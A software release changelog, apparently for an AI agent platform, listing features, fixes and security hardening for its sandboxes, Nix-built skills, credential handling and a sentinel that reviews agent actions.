### 📝 Add or update documentation

- docs: point changes to a bundled skill at overrides before a local copy

## v0.218.2 (2026-12-02)

### ⚡️ Improve performance

- perf: set a claimed pool sandbox up in one exec, pull only when the head moved

## v0.218.1 (2026-12-02)

### 🐛 Fix a bug

- fix: trust a sync's reached profile only when it was still in flight

### ⚡️ Improve performance

- perf: read_skill skips a marker exec after a finished sync, spans for its untimed steps

## v0.218.0 (2026-12-01)

### ✨ Introduce new features

- feat: hot sandboxes prefetch their user's recently used skills

### 🐛 Fix a bug

- fix: prefetch retries failed skills and ends nix-store in the pod

## v0.217.0 (2026-12-01)

### ✨ Introduce new features

- feat: hot sandboxes, pre-assigned to active users with their repo cloned

### 🐛 Fix a bug

- fix: hot member preparation survives vanished pods and revokes stray tokens

### 🔧 Add or update configuration files

- chore(chart): enable hot sandboxes by default

## v0.216.0 (2026-12-01)

### ✨ Introduce new features

- feat: admin sandbox overview shows the runtime's resource name
- feat: admin sandbox overview

### 🐛 Fix a bug

- fix: overview shows samples only of running sandboxes, no session link

### ✅ Add, update, or pass tests

- test: session engine tests await turns instead of fixed sleeps

## v0.215.0 (2026-12-01)

### ✨ Introduce new features

- feat(skills): remember when each user last activated each skill

## v0.214.0 (2026-12-01)

### ✨ Introduce new features

- feat(skills): discover skills in catalogs

### 💄 Add or update the UI and style files

- style(skills): group headings always on two lines
- style(skills): every group its own inset block, in both tabs
- style(skills): Discover looks like Installed, resting states muted

### 🐛 Fix a bug

- fix: pass gzipped git requests through to http-backend
- fix(skills): read catalogs added mid-refresh and retry failed skills

### ♻️ Refactor code

- refactor: repack knowledge repos from the archive sweep

### ⚡️ Improve performance

- perf: keep knowledge repos in one pack with a bitmap

### 🎨 Improve structure / format of the code

- style: leave the roots loop as it was

## v0.213.0 (2026-12-01)

### ✨ Introduce new features

- feat(skills): install and uninstall skills from the web UI
- feat(skills): mkSkill sets meta.description for nix search

### 🐛 Fix a bug

- fix(skills): refuse to uninstall an overridden skill up front

### ✅ Add, update, or pass tests

- test(skills): give the install test repo a committer identity

## v0.212.4 (2026-11-30)

### 🐛 Fix a bug

- fix: empty a resumed sandbox's older profile at start

### ⚡️ Improve performance

- perf: read_skill installs only the skill it reads

## v0.212.3 (2026-11-30)

### ⚡️ Improve performance

- perf: sandboxes substitute skill paths eight at a time

### 📝 Add or update documentation

- docs: point the substitution-jobs comment at its measurements

## v0.212.2 (2026-11-30)

### 🐛 Fix a bug

- fix: show skill icons and descriptions on the first list after a restart

## v0.212.1 (2026-11-30)

### 🐛 Fix a bug

- fix: a build cancelled before its first step no longer stays "building"
- fix: cap the builder's concurrent builds and stop superseded ones

## v0.212.0 (2026-11-30)

### ✨ Introduce new features

- feat: update all skills of a group, or all of them, in one commit

### 💄 Add or update the UI and style files

- style: quiet "Update all" in group headings, filled only globally

## v0.211.0 (2026-11-30)

### ✨ Introduce new features

- feat: skill icons, an emoji or lucide: reference in mkSkill

### 💄 Add or update the UI and style files

- ui: skill rows keep an icon slot, so names line up without one
- ui: lucide icons for the bundled skills, locked to helpers that take them

### 📌 Pin dependencies to specific versions

- chore: lock the seeded skills to the bundled skills with icons

### 📸 Add or update snapshots

- chore: the demo's read_skill cards carry their skill's icon

## v0.210.1 (2026-11-30)

### 🐛 Fix a bug

- fix: an attended turn may end without an answer

### 📝 Add or update documentation

- docs: done.content may be empty for an attended turn

## v0.210.0 (2026-11-30)

### ✨ Introduce new features

- feat: group the skill list by the repository the skills come from

### 💄 Add or update the UI and style files

- style: a folder icon in front of each skill group heading

### 🔒️ Fix security or privacy issues

- fix: strip userinfo from tarball, file and mercurial flake references

## v0.209.2 (2026-11-30)

### 🐛 Fix a bug

- fix: credential picker is a search input, so Bitwarden stops offering logins

## v0.209.1 (2026-11-30)

### ⬆️ Upgrade dependencies

- chore: Lock file maintenance

### 🐛 Fix a bug

- fix: open job notifications at the final answer

### ✅ Add, update, or pass tests

- test: keep run_agent_turn patched until the slot test finishes

## v0.209.0 (2026-11-30)

### ✨ Introduce new features

- feat: credential slots get a searched combobox instead of a datalist
- feat: server-side credential search and per-path lookup for skill slots
- feat: skill origins link to their source, the skill list carries descriptions

### 💄 Add or update the UI and style files

- ui: an updated skill row looks done at once, also collapsed
- ui: an opened skill row stands out from the panel, its badges on their own line
- ui: skill list as expandable rows, origin links to its repo

### 🔒️ Fix security or privacy issues

- fix: Bitwarden takes only item ids, so dot segments can't get past hide
- fix: flake references keep a forge's host and drop a git URL's credentials

### 🍱 Add or update assets

- docs: show the README screenshots in the reader's theme

### 🐛 Fix a bug

- fix: untyped credential entries rank with the slot's preferred type

## v0.208.4 (2026-11-29)

### ⏪️ Revert changes

- revert: side-by-side light/dark screenshots in PRs again

## v0.208.3 (2026-11-29)

### 💄 Add or update the UI and style files

- ui: compact sidebar header with search on demand

### ♿️ Improve accessibility

- fix: return focus to the magnifier when the sidebar search closes

### 📝 Add or update documentation

- docs: say how reviewers see the other theme
- docs: name the repo in the body-file call too
- docs: upload screenshots without a body, then write the picture tags
- docs: theme-aware PR screenshots with fixed widths

## v0.208.2 (2026-11-29)

### 💄 Add or update the UI and style files

- ui: explain what turning a skill off does
- ui: skill origin on its own line, its rev and update verdict below
- ui: leaner mobile session header and session list

### ⬆️ Upgrade dependencies

- chore: upgrade j178/prek-action action to v3.1.2

### 🐛 Fix a bug

- fix: keep the phone app bar on /?session= with an empty id

## v0.208.1 (2026-11-29)

### 🐛 Fix a bug

- fix: log no user decision for an escalation nobody answered
- fix: tell the sentinel how the user answered an escalation

### 📝 Add or update documentation

- docs: an unanswered escalation logs no user decision

## v0.208.0 (2026-11-29)

### ✨ Introduce new features

- feat: workspace disk usage in the sandbox stats, ranges only when they add something
- feat: sandbox CPU and RAM history in the environment tab

### 🐛 Fix a bug

- fix: sandbox stats show the working set and scale graphs to the peak

## v0.207.2 (2026-11-29)

### 🐛 Fix a bug

- fix: bound the first exec's wait for the start's skill profile sync
- fix: first exec after a sandbox start waits for the skill profile

### 💄 Add or update the UI and style files

- ui: hide the inspector's Content tab while it has nothing to show

### ♻️ Refactor code

- refactor: exec notes go below the output limit's cut

### 📝 Add or update documentation

- docs: the Content tab appears only once the session has content

## v0.207.1 (2026-11-29)

### 🐛 Fix a bug

- fix: keep the leftover note below the cut and the exit code in failed tool listings
- fix: keep a failed exec's exit code below the output limit

## v0.207.0 (2026-11-28)

### ✨ Introduce new features

- feat: show exec stdout, stderr, duration and exit code apart in the tool card

### 🐛 Fix a bug

- fix: the card's spill note names only the saved file

### 💄 Add or update the UI and style files

- ui: compact durations in the exec header and the waiting indicator

### ♻️ Refactor code

- refactor: one streams field with the exec's notes, and steadier card facts

## v0.206.1 (2026-11-28)

### 💄 Add or update the UI and style files

- ui: drop the redundant "Session" from the session menus' items

### 📝 Add or update documentation

- docs: retake the skill updates screenshot on the new skills page

## v0.206.0 (2026-11-28)

### ✨ Introduce new features

- feat: give skills their own pages, addressed by name

### 🐛 Fix a bug

- fix: link override directories, one overridden flag, hint below the files

## v0.205.0 (2026-11-28)

### ✨ Introduce new features

- feat: report a skill update only when the skill's directory changed

### 🐛 Fix a bug

- fix: let nix eval pass the locked attrs to the skill directory expression
- fix: address review on the skill directory comparison

## v0.204.3 (2026-11-28)

### 🐛 Fix a bug

- fix: roll the bitwarden pod when its nginx config changes

## v0.204.2 (2026-11-28)

### 💄 Add or update the UI and style files

- ui: label the tool cards of list_skills, read_tool_output and show_artifact

## v0.204.1 (2026-11-28)

### 🐛 Fix a bug

- fix: send bw serve a Host it accepts and no Origin

## v0.204.0 (2026-11-28)

### ✨ Introduce new features

- feat: override shared skills in skills/flake.nix; SKILL.md frontmatter moves into Nix

### 🐛 Fix a bug

- fix: point a failed build on old helpers at the update
- fix: build the skill directory only when the manifest names one
- fix: give the archive hint for a missing readFile path too
- fix: address review on skill overrides

### 📌 Pin dependencies to specific versions

- deps: pin the bundled skills and examples to the migrated helpers

## v0.203.4 (2026-11-28)

### 🍱 Add or update assets

- docs: show the skill update view in the README

## v0.203.3 (2026-11-28)

### 🍱 Add or update assets

- docs: retake the README screenshots

### 🐛 Fix a bug

- fix: bootstrap the demo knowledge repo like the server does

## v0.203.2 (2026-11-28)

### 🐛 Fix a bug

- fix: drop the IPv4-mapped prefix the API server rejects from the builder egress policy

### 📝 Add or update documentation

- docs: name Kustomize helmCharts like the rest of the docs
- docs: Flux runs a real Helm upgrade, so lookup works there
- docs: warn that GitOps renders regenerate the builder token

## v0.203.1 (2026-11-28)

### 🐛 Fix a bug

- fix: replay pending approvals without a dead risk_level field
- fix: keep data PVCs and the Postgres Secret on helm uninstall

### 📝 Add or update documentation

- docs: address review on the docs drift pass
- docs: fix drift between docs and implementation

## v0.203.0 (2026-11-28)

### ✨ Introduce new features

- feat: fetch skill inputs from private repositories

### 🔒️ Fix security or privacy issues

- fix: require a narHash on skill lock entries, and other review fixes

## v0.202.0 (2026-11-28)

### ✨ Introduce new features

- feat: export the helpers' https URL host check as skill.urlHost

## v0.201.0 (2026-11-28)

### ✨ Introduce new features

- feat: web, carapace and ferret as external inputs (WIP)
- feat: OAuth credential slots, MCP URLs from settings
- feat: credential slots of type oauth (WIP)
- feat: credential slots, bound in skills/config.json
- feat: seed skills/config.json and write the skills flake's outputs with skillsFlake
- feat: settings for skills, resolved per instance from skills/config.json

### 🐛 Fix a bug

- fix: fill the sandbox git identity with the sandbox's hostname
- fix: evaluate each skill's manifest on its own, so one broken skill fails only itself
- fix: read bundled configuration by whole lines, keep copies it cannot convert, handle pre-flake copies
- fix: check MCP URLs on the command, document OAuth slots in the manifest and cgate answer
- fix: slot template and checks, carapace-cli off after an upgrade, drop unused slot plumbing
- fix: keep a turned-off skill off while it re-keys, tell the sentinel where a command's needs came from

### 📌 Pin dependencies to specific versions

- chore: lock the seeded skills, now all inputs on carapace
- chore: lock the seeded skills and ferret to helpers with OAuth slots
- chore: lock the seeded and bundled skills to helpers with credential slots

### 💄 Add or update the UI and style files

- ui: lead a skill's evaluation error with Nix's message, the trace behind a toggle

### 🔒️ Fix security or privacy issues

- fix: vault listing and slot binding need a browser session; harden config edits

### ♻️ Refactor code

- refactor: report config.json entries of unlisted skills on the server instead of failing every skill

### 📝 Add or update documentation

- docs: the web search skill also has to be turned on
- docs: the README tells the shareable skill flakes story
- docs: keep Renovate to the skills flake, pinned tags can move, catalog until /compact
- docs: sharing and consuming skills, pinning, and Renovate on a knowledge repo
- docs: a leftover config.json entry is reported, not fatal
- docs: every bundled skill comes from carapace main, configured in config.json
- docs: settings, skills/config.json, the manifest and cgate --command

### 🚧 Work in progress

- wip: no configuration badges for a skill that is off
- wip: credential slots in the skill config form
- wip: settings form in the skill table
- wip: skill config routes and tests
- wip: skill settings from the declarations, config.json edits

### 🎉 Begin a project

- Start portable skills, phase 3 (#621)
- Start portable skills, phase 2 (#621)

### ✅ Add, update, or pass tests

- test: the upgrade script moves bundled configuration into config.json
- test: settings, turned-off skills and the gate's store path lookup

### 🎨 Improve structure / format of the code

- style: nixfmt the skill helpers

### 💡 Add or update comments in source code

- docs: say why the gate's fallback to the command name grants nothing

## v0.200.0 (2026-11-27)

### ✨ Introduce new features

- feat: apply a skill update from the Knowledge view
- feat: add a script that lists an existing repo's skills in skills/flake.nix
- feat: take the config-free bundled skills from carapace main
- feat: show skill origins and update checks in the UI and to the agent
- feat: list the instruction-only bundled skills in the seeded skills flake
- feat: read the skill catalog and SKILL.md from the build output
- feat: put the skill directory into the skill package
- feat: check skills for updates in the builder
- feat: build skills from the top-level skills flake

### 🐛 Fix a bug

- fix: keep the checkout clean when a skill update commit fails, and guard all of skills/
- fix: check every name first, keep unset-up bundled skills off, stage only the script's changes
- fix: keep a skill's last succeeded build while it rebuilds
- fix: keep slashes in flake reference dirs and the skill table readable on a phone
- fix: reference the skill directory instead of linking it
- fix: let a reset overwrite assets copied from the Nix store
- fix: resolve the sentinel's skill files through skills/flake.nix

### 📌 Pin dependencies to specific versions

- chore: lock the seeded skills to the commit that has them as mini-flakes
- chore: lock bundled skills and examples to the referencing helpers
- chore: lock bundled skills and examples to helpers with src

### 🔒️ Fix security or privacy issues

- fix: refuse builder-local inputs anywhere in the lock, update in a throwaway store
- fix: build each skill from only its own part of skills/, refuse builder-local inputs, limit builder egress

### ♻️ Refactor code

- refactor: check for updates when skills/ changed, not after every push
- refactor: serve the sentinel's skill files from the build

### 📝 Add or update documentation

- docs: describe the script's refusals and the skills it keeps off
- docs: upgrade existing knowledge repos with the skills flake script
- docs: bump the seeded skills with the helpers on a release
- docs: describe skills read from their build output
- docs: teach create-skill to list a skill in skills/flake.nix
- docs: say which bundled skills the seeded skills flake lists

### 🚧 Work in progress

- wip: Update button in the skill table
- wip: apply a skill update from the UI (backend)

### ✅ Add, update, or pass tests

- test: wait for the answer instead of a fixed 50 ms
- test: expect the instruction-only skills in the seeded skills flake

### 💚 Fix CI Build

- fix: smoke-test the builder with a skills flake and a skill name

### 🎉 Begin a project

- Start portable skills, phase 1 (#621)

## v0.199.2 (2026-11-27)

### 🐛 Fix a bug

- fix: keep the text in flight when the chat catches up after a reconnect
- fix: catch up from the history after a WebSocket reconnect
- fix: a read_skill card without a result says so
- fix: pass tool_call_id from the sandbox file ops

### 🏷️ Add or update types

- types: return Generator from the remaining context managers
- types: annotate the remaining untyped signatures
- types: type the exec callback and drop stale ignores and casts

### 💄 Add or update the UI and style files

- ui: a smaller hourglass and a 32 px waiting line
- ui: tortoise props at about twice their size
- ui: a tortoise big enough to read its pose

### ♻️ Refactor code

- refactor: drop the native-tool branch from the history truncation too
- refactor: close only function tool calls when a turn is cancelled
- refactor: read UPDATE/DELETE row counts through affected_rows

### 👷 Add or update CI build system

- ci: verify and publish the release commit in its own push run

### ✅ Add, update, or pass tests

- test: a cancelled turn without open calls gets no synthetic returns
- test: read the whole probe request before the fake proxy answers

### 💡 Add or update comments in source code

- docs: say why the sandbox file ops pass no tool_call_id

## v0.199.1 (2026-11-27)

### 🐛 Fix a bug

- fix: only the current turn's open card claims the waiting line
- fix: the tortoise states user waits plainly and keeps its counter

### ♻️ Refactor code

- refactor: span names clients match on as constants

## v0.199.0 (2026-11-26)

### ✨ Introduce new features

- feat: session row menu, two-line rows and archive with undo

### 🐛 Fix a bug

- fix: harden the archive undo flow from review

### 💬 Add or update text and literals

- copy: "Session" in the German UI, a shorter new-session button and sandbox warning

## v0.198.0 (2026-11-26)

### ✨ Introduce new features

- feat: knowledge sync row above the account row

### 🐛 Fix a bug

- fix: let a late sentinel verdict finish its pending card
- fix: run the knowledge sync's pull and push as one action

## v0.197.0 (2026-11-26)

### ✨ Introduce new features

- feat: sandbox liveness after the session id in the chat header

## v0.196.1 (2026-11-26)

### 🔧 Add or update configuration files

- chore(frontend): update Next.js-generated agent rules
- chore: move the dev stack port block to 7500-7599

## v0.196.0 (2026-11-26)

### ✨ Introduce new features

- feat: replay running spans on connect and time exec lock waits

### 🐛 Fix a bug

- fix: revive a stopped card only from a replayed span
- fix: forget running spans when the turn ends

## v0.195.0 (2026-11-26)

### ✨ Introduce new features

- feat: show what a tool call waits for while it runs

### ♻️ Refactor code

- refactor: keep the step's phrase and counter steady during sentinel reviews

## v0.194.0 (2026-11-26)

### ✨ Introduce new features

- feat: native process-compose dev stack with isolated sandbox instances

### 🐛 Fix a bug

- fix: reach the dev server over unix sockets on Linux and check the proxy's own answer
- fix: keep the dev stack server's git config out of ~/.gitconfig
- fix: load dev images under their hash tag and fail on an unknown sandbox bind host

### 📝 Add or update documentation

- docs: list what the dev stack needs before nix develop
- docs: say why the dev stack's relay sits on two networks

## v0.193.10 (2026-11-26)

### 🐛 Fix a bug

- fix: fail a re-attach whose session env cannot be built
- fix: run the skill profile sync with the session env
- fix: stop long chats from making the whole page scroll

## v0.193.9 (2026-11-26)

### 🐛 Fix a bug

- fix: leave room for Haiku 5.5's default thinking in the extraction cap
- fix: default the sentinel and title models to claude-haiku-5-5
- fix: keep denied tool calls out of the tool id map
- fix: give parallel tool results and approvals their own call's tool id

### ✅ Add, update, or pass tests

- test: move fixtures that rely on the default models to claude-haiku-5-5

## v0.193.8 (2026-11-26)

### 🐛 Fix a bug

- fix: resolve the sandbox address before creating the network and name both fixes
- fix: isolate sandbox instances and make the sandbox-facing address explicit

### ♻️ Refactor code

- refactor: require the sandbox network name in SandboxManager

## v0.193.7 (2026-11-26)

### ⬆️ Upgrade dependencies

- chore: Lock file maintenance

### 💚 Fix CI Build

- fix: rename credential list() to search()
- fix: build the pruned Bitwarden CLI on current nixpkgs

## v0.193.6 (2026-11-26)

### 🐛 Fix a bug

- fix: copy the Bitwarden bundle without read-only directory modes

## v0.193.5 (2026-11-26)

### 💄 Add or update the UI and style files

- style: keep the session meta line to one short line
- style: option switches as a compact settings list, visible off state
- style: bring the option icons back to the inspector switches
- style: option help text, copy session ID in the ⋯ menu, tab scroll reset
- style: inspector closed by default, in tabs, slimmed

## v0.193.4 (2026-11-26)

### 💄 Add or update the UI and style files

- style: menu busy spinner, compact back link on phones, focus contrast
- style: session ⋯ menu instead of the Chat/Debug toggle

## v0.193.3 (2026-11-26)

### 💄 Add or update the UI and style files

- style: drop the border under the sidebar logo header
- style: fold Knowledge, Memory and Settings into the account menu
- style: labeled sidebar navigation with account row at the bottom

### 🐛 Fix a bug

- fix: keep the knowledge git dot current after a refresh

## v0.193.2 (2026-11-26)

### 💄 Add or update the UI and style files

- style: address review: contrast, models toggle state, tab hover
- style: petrol design tokens, semantic status colors, fewer borders

## v0.193.1 (2026-11-26)

### 🐛 Fix a bug

- fix: let sandboxes reach the proxy while the server pod starts

## v0.193.0 (2026-11-25)

### ✨ Introduce new features

- feat: bring the generating phrases back for prompt and thinking
- feat: teach the tortoise more poses and phrases
- feat: let the tortoise act out what the agent is waiting on

### 🐛 Fix a bug

- fix: keep the stall clock running between requests

### ✏️ Fix typos

- fix: give the English word-by-word phrase its verb

### ♻️ Refactor code

- refactor: calm the waiting line down

### ✅ Add, update, or pass tests

- test: fire the sentinel timeout between requests deterministically

## v0.192.0 (2026-11-25)

### ✨ Introduce new features

- feat: highlight heredocs written by tee with stdout silenced
- feat: highlight heredoc scripts in exec and streaming tool calls

### 🐛 Fix a bug

- fix: keep blank lines that end an exec command fragment

### 💄 Add or update the UI and style files

- ui: label the exec card's blocks command and output

### ⚡️ Improve performance

- perf: highlight only the last lines of a streaming preview

## v0.191.0 (2026-11-25)

### ✨ Introduce new features

- feat: CARAPACE_SANDBOX_EGRESS_SELF_TEST to skip the start-up egress check
- feat: cgate request --tunnel opens TCP tunnels for the running exec
- feat: give the skill builder its own privileged namespace by default
- feat: read_skill lists an MCP server's tools through its own command
- feat(cli, matrix): show what read_skill waits for
- feat(frontend): read_skill cards with build and sync progress; drop activation leftovers
- feat: read skills with read_skill instead of activating them
- feat(skills): bundled skills with commands are flakes; drop the example skill
- feat(skills): export the CLI client of the pinned commit to skill flakes
- feat(frontend): build panel for skills in the Knowledge view
- feat(knowledge): show a skill's build and retry a failed one
- feat(server): keep the builder's GC roots on the skill trees of all heads
- feat(builder): collect garbage after a grace period and retry failed builds
- feat(sandbox): substitute Nix paths from the builder cache through the proxy
- feat(builder): serve the store and upstream caches as one binary cache
- feat: skill commands on PATH through a Carapace-managed session profile
- feat: MCP servers as CLIs through the `mcp` bridge and `mcpCommands`
- feat: build skill trees when a knowledge repo head changes
- feat: tell the sentinel in plain lines which flake inputs a push changes
- feat: stop gating exec, the sandbox boundary is where the sentinel decides
- feat: mkSkill and uv, npm, pnpm helpers in the Carapace flake
- feat: builder.namespace keeps Pod Security privileged off the sandboxes
- feat: skill builder service
- feat: refuse to start when sandboxes have direct egress
- feat: cgate request declares a command's needs up front
- feat: boundary requests become the primary sentinel decision
- feat: build the sandbox image with Nix

### 🐛 Fix a bug

- fix: record a shared domain review once, not per waiting connection
- fix: migration 0019 leaves verdict calls with unparsable args as they are
- fix: refuse internal destinations at cgate request and say why
- fix: don't fail demo-nix-pages on qpdf warnings
- fix: give the egress-check probe a fresh name per start
- fix: sandboxes find the server's proxy under any Helm release name
- fix: a failed tunnel open no longer looks open, and IP tunnels are refused
- fix: let helm uninstall remove the builder namespace
- fix: a cancelled read_skill no longer cancels the shared build
- fix(skills): review fixes for the bundled skill flakes
- fix(server): one unreadable repo no longer stops the builder roots of all others
- fix(sandbox): fetch the builder's cache keys for every sandbox and fail without them
- fix: tell refused skills from an unavailable builder
- fix: validate skill needs at evaluation, make wrapper denial checks count
- fix: egress check tests no longer read the host's resolv.conf
- fix: assert no python lands in /bin and explain who reads the locale path
- fix: give the egress probe a positive control and probe cluster DNS
- fix: key boundary follow-ups on the exec, validate cgate input
- fix: grant boundary approvals only to the exec that asked
- fix: raise when the exec websocket closes before the status frame

### 🔒️ Fix security or privacy issues

- fix: keep the skill profile sync out of proxy-bypass windows
- fix(builder): bound cache NAR names and follow redirects to public https hosts only
- fix: fetch MCP bearer tokens through fetch_for_sandbox too
- fix: one fetch_for_sandbox for every value bound for a sandbox
- fix: quote lock-derived values and cap the flake.lock walk
- fix: keep reviewing exec calls that carry skill contexts
- fix: resolve names only after the domain decision, close IPv6 embeddings
- fix: session proxy refuses private and internal destinations
- chore: lock the example skills to the skills subflake

### ♻️ Refactor code

- refactor: drop the sentinel's revise verdict
- refactor: drop the pnpm skill helper, add a plain-nixpkgs example
- refactor: ferret is an mcpCommands flake instead of mcp frontmatter
- refactor: drop activation leftovers and the gated exec from the clients
- refactor: ship nixpkgs unpacked in the sandbox image, plus a lite variant for Macs
- refactor: rename max_sentinel_calls_per_tool_call to max_sentinel_calls_per_exec
- refactor: skill helpers as a subflake, so skill locks stay small

### 🍱 Add or update assets

- demo: the pancake turn has no gate spans
- demo: blocked, revised and pending demos go through the boundary and the push

### 👷 Add or update CI build system

- ci: pin the bundled skills and build them against their locks
- ci: allow user namespaces for the builder on Ubuntu runners

### 🔧 Add or update configuration files

- chore(demo): seed read_skill turns instead of use_skill
- chore(deploy): point the server at the builder cache in Compose and Helm

### ⬆️ Upgrade dependencies

- chore: upgrade logfire to 6.0.0

### 📈 Add or update analytics or track code

- feat: time the skill profile sync as a span

### 💄 Add or update the UI and style files

- ui: approval badges only for decisions, an icon per verdict, tooltips

### 💬 Add or update text and literals

- feat: tell the agent that read_skill sees only pushed skills

### ⚡️ Improve performance

- perf: upload into the sandbox over exec stdin in one exec

### 📝 Add or update documentation

- docs: an unclear credential request is denied to ask, not escalated
- docs: deny to ask also covers credential requests
- docs: the proxy sends the explanation too, clients mostly drop it
- docs: deny to ask what a push or an up-front request is for
- docs: move the skill-source note to the shared ApprovalSource type
- docs: add the skill builder to host iteration
- docs: title the Nix highlight like the tagline
- docs: tagline reads Nix-based Skills
- docs: lead the README with skills as Nix flakes
- docs: list cluster DNS and outbound traffic in the server egress note
- docs: server egress to the builder namespace under restricted egress
- docs: the upgrade guide names the server Service setting
- docs: link the profile sync measurements, document the server Service setting
- docs: domains are approved per exec everywhere, no session allowlist
- docs: per-exec domains in sandbox.md, builder and boundary review in architecture.md
- docs: guide review fixes; boundary review in README, policy and security docs
- docs: guide review fixes; builder in the Kubernetes docs and chart README
- docs: approval requests come from the autonomy limit, audit entries say auto_allowed
- docs: no tool call is reviewed; drop the always-empty approval risk level
- docs: the builder namespace goes with helm uninstall
- docs: per-exec credentials, ferret is a flake, unchecked store path match
- docs: guide for upgrading an existing install to skill flakes
- docs: AGENTS.md no longer names skill MCP tools as a known cache break
- docs: the skill development loop uses nix shell path:
- docs: bundled skill flakes and their release pin
- docs(skills): create-skill teaches the flake format and the development loop
- docs: where users see skill builds
- docs: builder garbage collection, retry and store sizing
- docs: builder NetworkPolicy and upstream cache list semantics
- docs: the builder smoke covers the binary cache
- docs: the builder's binary cache and how sandboxes reach it
- docs: the session proxy refuses an internal builder
- docs: state the builder's evaluator-escape, proxy and Pod Security limits

### 🔥 Remove code or files

- chore: drop skill-specific tools from the sandbox image
- remove: the session-wide domain allowlist nothing fills any more
- remove: drop the unreachable tool-level sentinel gate
- remove: drop the risk level from approval cards
- remove: drop the activator's git config and stale context comments
- remove: old command, network and credential frontmatter of the bundled skills

### ✅ Add, update, or pass tests

- test: the waiting indicator test runs on a frozen clock
- test: the tunnel test command is no MCP server either
- test: check cgate and the egress probe's tools in the sandbox image
- test: run write tests with bash from PATH, the Nix sandbox has no /bin/bash

### 🚧 Work in progress

- chore: start integration branch for Nix-native skills (#548)

### 💚 Fix CI Build

- ci: give the smoke server a host data dir so sandboxes can bind their workspace

## v0.190.1 (2026-11-22)

### 🔧 Add or update configuration files

- chore: drop digest pins from docker-compose images

## v0.190.0 (2026-11-22)

### ✨ Introduce new features

- feat: list session artifacts in the session detail sidebar

### 💄 Add or update the UI and style files

- style: use one AppWindow artifact icon everywhere
- fix: place session artifacts below the knowledge notice, say "changed" for the time

### 💬 Add or update text and literals

- fix: label session artifacts as new or updated beside their last change

## v0.189.0 (2026-11-22)

### ✨ Introduce new features

- feat: show artifacts in chat as live references

### 🐛 Fix a bug

- fix: show missing artifacts in the collapsed row, tighten send_file refusal

## v0.188.2 (2026-11-22)

### 🐛 Fix a bug

- fix: count model-generated files as media, list "other" in the docs
- fix: estimate media as a flat 1,600 tokens instead of tokenizing base64

## v0.188.1 (2026-11-22)

### ⚡️ Improve performance

- perf: read sandbox files out in 4 MiB chunks instead of 12 KiB

### ✅ Add, update, or pass tests

- test: cover multi-chunk and short sandbox reads, cap read error output

## v0.188.0 (2026-11-22)

### ✨ Introduce new features

- feat: the titler's second run keeps the first title unless the topic changed

### 🐛 Fix a bug

- fix: titler names the conversation's main topic, not the latest follow-up

### ♻️ Refactor code

- refactor: neutral title anchor, test which title run gets it

## v0.187.0 (2026-11-20)

### ✨ Introduce new features

- feat: let the sentinel allow with a comment for the agent

### 🐛 Fix a bug

- fix: keep the system-tag announcement fixed so sentinel comments don't break the prompt cache

### ♻️ Refactor code

- refactor: sentinel comments as an optional field on allow, sent as system messages

### ✅ Add, update, or pass tests

- test: the system-tag announcement leads the agent's cached system blocks

## v0.186.6 (2026-11-20)

### ⬆️ Upgrade dependencies

- chore: upgrade postgres Docker tag to v19 (#546)

## v0.186.5 (2026-11-19)

### 🔒️ Fix security or privacy issues

- fix: give the sandbox no DNS

### 📝 Add or update documentation

- docs: the NetworkPolicy blocks sandbox DNS, dnsPolicy only fails fast

## v0.186.4 (2026-11-19)

### 🐛 Fix a bug

- fix: open job notifications at the agent's first event

### 📝 Add or update documentation

- docs: describe where job notifications open

## v0.186.3 (2026-11-18)

### 🐛 Fix a bug

- fix: address review of the leftover process kill

### 🔒️ Fix security or privacy issues

- fix: kill leftover sandbox processes before every exec

## v0.186.2 (2026-11-18)

### 🐛 Fix a bug

- fix: keep a failed turn's finished steps in the history

### 💄 Add or update the UI and style files

- feat: show an unexpected error as one line with its traceback folded

### ♻️ Refactor code

- refactor: keep interrupted responses, cap the error text, test the turn wiring

### 🎨 Improve structure / format of the code

- style: align the live error object's indentation
- style: drop the formatting churn, fix the snapshot docstring

## v0.186.1 (2026-11-18)

### 🐛 Fix a bug

- fix: size exec chunks for the binary url-encoding worst case
- fix: keep sandbox exec payloads under the k8s exec URL limit

## v0.186.0 (2026-11-17)

### ✨ Introduce new features

- feat: shimmering status line and braille spinners for running work

### 💄 Add or update the UI and style files

- style: status line at row size, softer shimmer peak
- style: slow the braille spinner to 120 ms per frame
- style: braille spinners one size up next to row text

### 🐛 Fix a bug

- fix: drive braille spinners from one wall clock, anchor the shimmer

## v0.185.0 (2026-11-17)

### ✨ Introduce new features

- feat: make exec a strict tool so its title streams first
- feat: the request's counter moves onto the tool card being written
- feat: exec's title streams first and heads the live card
- feat: tool-call phase and live counter in the waiting label
- feat: a running tool call's card names the step it waits for
- feat: stream agent tool calls to clients while the model writes them
- feat: tool cards appear and fill while the model writes the call
- feat: span notifications name their kind, name and tool call

### 🐛 Fix a bug

- fix: a multi-line command shows only its first line in the tool row
- fix: steps belong to the outermost tool call, not the sentinel's own
- fix: a socket drop is not a turn end, not-run cards keep their place
- fix: a tool call keeps its provider id without a streamed card
- fix: unsaved counter ticks, output tools as generating, no stale tool name
- fix: warn when a streamed tool call's id changes, require tool_call_id at the gate
- fix: not-run cards survive the end-of-turn refetch, a repeated id opens a new card

### 💄 Add or update the UI and style files

- style: no "~" before the streamed token count

### 💬 Add or update text and literals

- feat: tell models to write the exec title before the command

### ⚡️ Improve performance

- perf: send live tool args and the token counter more often

### 📝 Add or update documentation

- docs: say only GPT needs strict mode for the exec arg order
- docs: output tool calls count as generating
- docs: a call that never runs stays visible as not run

### ✅ Add, update, or pass tests

- test: token handlers only broadcast, the sink promotes activity

## v0.184.2 (2026-11-17)

### 🐛 Fix a bug

- fix: dedupe bypass domain notifications outside the agent exec path

### ✅ Add, update, or pass tests

- test: bypassed container exec keeps an enclosing exec's dedupe set

## v0.184.1 (2026-11-17)

### ⬆️ Upgrade dependencies

- chore: upgrade all routine dependency updates
- chore: upgrade pnpm to 12.21.0

## v0.184.0 (2026-11-17)

### ✨ Introduce new features

- feat: duration pill on a square-root scale
- feat: duration pill scales with the request's duration
- feat: cache-hit pill scales with the request's input
- feat: debug view tabs in two groups, request table grouped by turn
- feat: failed and stopped turns link to their timeline too
- feat: preparation and compaction as their own timeline categories
- feat: link a turn's last bubble to its timeline
- feat: timing spans for tools, gate, sentinel, waits, credentials and compaction
- feat: record when the first token arrives, for every LLM role
- feat: timeline tab in the debug view
- feat: sandbox, skill, exec, file and domain spans in the turn timeline
- feat: turn ids, timing spans and the turn timeline API

### 🐛 Fix a bug

- fix: hit-rate column goes with the cache reads, review nits
- fix: turn list scrolls only itself, finished turns blue, start times with seconds
- fix: turn list columns line up across rows, no scrollIntoView promise as effect cleanup
